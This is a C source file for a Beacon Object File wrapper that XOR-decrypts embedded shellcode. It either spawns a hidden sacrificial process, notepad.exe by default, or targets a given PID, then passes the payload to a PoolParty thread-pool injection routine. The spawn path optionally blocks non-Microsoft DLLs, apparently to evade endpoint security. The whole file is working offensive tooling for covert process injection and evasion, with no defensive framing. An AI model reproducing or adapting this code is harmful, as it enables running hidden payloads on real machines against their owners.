/*
 * pool_dispatch.c — combined BOF wrapper linked via `ld -r` with one PoolPartyBof_VN.x64.o
 * (whose entry `go` is renamed to PP_ENTRY during build).
 *
 * Manual arg fields ([u32 count] + length-prefixed records):
 *   0: mode ("spawn" | "inject")
 *   1: tech ("pool" — ignored by dispatcher, kept for uniform format)
 *   2: hostExe (skeleton path for spawn, NUL; empty for inject)
 *   3: pid (4 raw bytes uint32 LE, for inject)
 *   4: 16-byte XOR key || cipher(shellcode)
 *
 * Calls PP_ENTRY(packedBeaconArgs, size) with classic BeaconData format:
 *   [u32 bodySize][i32 pid][u32 scLen][shellcode bytes]
 */
#include <windows.h>

__declspec(dllimport) void BeaconPrintf(int type, const char *fmt, ...);
extern void PP_ENTRY(char *data, int len);

#ifndef PP_VARIANT
#define PP_VARIANT 7
#endif

static void pcopy(void *dst, const void *src, unsigned int n) {
    unsigned char *d = (unsigned char *)dst; const unsigned char *s = (const unsigned char *)src;
    while (n--) *d++ = *s++;
}
static void pzero(void *dst, unsigned int n) {
    unsigned char *d = (unsigned char *)dst;
    while (n--) *d++ = 0;
}

void go(char *data, int len) {
    if (!data || len < 32) { BeaconPrintf(0, "[pool] bad args\n"); return; }
    unsigned char *cur = (unsigned char *)data, *end = cur + len;
    cur += 4; /* field count */
    unsigned char *rec = NULL, *pHost = NULL, *pPid = NULL, *pMode = NULL, *pFlg = NULL;
    DWORD lRec = 0, lHost = 0, lPid = 0, lMode = 0, lFlg = 0, l = 0;
    int idx = 0;
    while (cur + 4 <= end && idx < 8) {
        unsigned char *fld = cur + 4;
        l = *(DWORD *)cur;
        if (l > (DWORD)(end - fld)) break;
        if (idx == 0) { pMode = fld; lMode = l; }
        else if (idx == 2) { pHost = fld; lHost = l; }
        else if (idx == 3) { pPid = fld; lPid = l; }
        else if (idx == 4) { rec = fld; lRec = l; }
        else if (idx == 5) { pFlg = fld; lFlg = l; }
        cur = fld + l;
        idx++;
    }
    if (!rec || lRec < 16 + 16 || !pPid || lPid < 4 || !pMode || lMode < 2) { BeaconPrintf(0, "[pool] bad fields\n"); return; }

    int isSpawn = (pMode[0] == 's' && pMode[1] == 'p');
    DWORD pid = *(DWORD *)pPid;
    int scLen = (int)(lRec - 16);
    unsigned char *sc = (unsigned char *)VirtualAlloc(NULL, scLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    for (int i = 0; i < scLen; i++) sc[i] = rec[16 + i] ^ rec[i & 15];

    PROCESS_INFORMATION pi; pzero(&pi, sizeof(pi));
    if (isSpawn) {
        char host[512]; unsigned long hl = lHost > 1 ? (lHost - 1) : 0;
        if (hl > 511) hl = 511;
        for (unsigned long i = 0; i < hl; i++) host[i] = (char)pHost[i];
        host[hl] = 0;
        if (!host[0]) {
            const char *d = "C:\\Windows\\System32\\notepad.exe";
            hl = 0; while (*d && hl < 500) host[hl++] = *d++;
            host[hl] = 0;
        }
        STARTUPINFOA si; pzero(&si, sizeof(si)); si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
        int blockDll = (pFlg && lFlg > 2 && pFlg[0] == 'b' && pFlg[1] == 'l');
        STARTUPINFOEXA siEx; pzero(&siEx, sizeof(siEx)); siEx.StartupInfo = si;
        unsigned char attrBuf[256]; pzero(attrBuf, sizeof(attrBuf));
        DWORD cFlg = CREATE_NO_WINDOW;
        LPSTARTUPINFOA siP = &si;
        if (blockDll) {
            typedef BOOL (WINAPI *fnInitAttr)(LPPROC_THREAD_ATTRIBUTE_LIST, DWORD, DWORD, PSIZE_T);
            typedef BOOL (WINAPI *fnUpdAttr)(LPPROC_THREAD_ATTRIBUTE_LIST, DWORD, DWORD_PTR, PVOID, SIZE_T, PVOID, PSIZE_T);
            HMODULE k32h = GetModuleHandleA("kernel32.dll");
            fnInitAttr initA = (fnInitAttr)GetProcAddress(k32h, "InitializeProcThreadAttributeList");
            fnUpdAttr updA = (fnUpdAttr)GetProcAddress(k32h, "UpdateProcThreadAttribute");
            if (initA && updA) {
                SIZE_T asz = 0;
                initA((LPPROC_THREAD_ATTRIBUTE_LIST)attrBuf, 1, 0, &asz);
                if (asz && asz <= 256) {
                    pzero(attrBuf, 256);
                    if (initA((LPPROC_THREAD_ATTRIBUTE_LIST)attrBuf, 1, 0, &asz)) {
                        DWORD64 pol = 0x0001ULL << 44;
                        if (updA((LPPROC_THREAD_ATTRIBUTE_LIST)attrBuf, 0, PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY, &pol, sizeof(pol), NULL, NULL)) {
                            cFlg |= EXTENDED_STARTUPINFO_PRESENT; siEx.StartupInfo.cb = sizeof(STARTUPINFOEXA); siP = (LPSTARTUPINFOA)&siEx;
                        }
                    }
                }
            }
        }
        if (!CreateProcessA(host, NULL, NULL, NULL, FALSE, cFlg, NULL, NULL, siP, &pi)) {
            BeaconPrintf(0, "[pool] spawn CreateProcess fail gle=%lu\n", GetLastError());
            SecureZeroMemory(sc, scLen); VirtualFree(sc, 0, MEM_RELEASE);
            return;
        }
        pid = pi.dwProcessId;
        Sleep(700); /* let unsuspended skeleton initialize default thread pool */
        BeaconPrintf(0, "[pool] spawned skeleton pid=%lu — PoolParty V%d\n", pid, PP_VARIANT);
    }

    unsigned int body = (unsigned int)(8 + scLen);
    unsigned int total = 4 + body;
    unsigned char *buf = (unsigned char *)VirtualAlloc(NULL, total, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    *(DWORD *)(buf + 0) = body;
    *(DWORD *)(buf + 4) = pid;
    *(DWORD *)(buf + 8) = (DWORD)scLen;
    pcopy(buf + 12, sc, (unsigned int)scLen);

    PP_ENTRY((char *)buf, (int)total);

    SecureZeroMemory(buf, total); VirtualFree(buf, 0, MEM_RELEASE);
    SecureZeroMemory(sc, scLen); VirtualFree(sc, 0, MEM_RELEASE);
    if (isSpawn) {
        if (pi.hThread) CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }
}
